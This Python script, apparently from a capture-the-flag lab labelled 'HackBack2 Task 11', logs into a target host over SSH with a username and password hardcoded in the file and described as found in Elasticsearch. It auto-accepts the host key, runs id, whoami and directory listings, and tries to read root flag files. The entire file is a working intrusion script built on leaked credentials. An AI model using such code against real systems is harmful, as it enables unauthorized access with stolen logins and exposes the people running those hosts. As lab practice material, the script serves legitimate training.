"""Conexión SSH con credenciales halladas en Elasticsearch (HackBack2 Task 11)."""
import sys, paramiko

HOST = sys.argv[1] if len(sys.argv) > 1 else '10.80.173.184'
USER = sys.argv[2] if len(sys.argv) > 2 else 'l33tperson'
PWD = sys.argv[3] if len(sys.argv) > 3 else '9Qs58Ol3AXkMWLxiEyUyyf'

c = paramiko.SSHClient()
c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
c.connect(HOST, 22, USER, PWD, timeout=20, look_for_keys=False, allow_agent=False)
print('CONNECTED as', USER)
for cmd in (sys.argv[4:] or ['id; whoami; hostname; ls -la /; ls -la /root 2>&1; cat /root/root.txt 2>&1; cat /root.txt 2>&1']):
    stdin, stdout, stderr = c.exec_command(cmd, timeout=30)
    print('$', cmd)
    print(stdout.read().decode('utf-8', 'replace'))
    e = stderr.read().decode('utf-8', 'replace')
    if e: print('ERR:', e)
c.close()
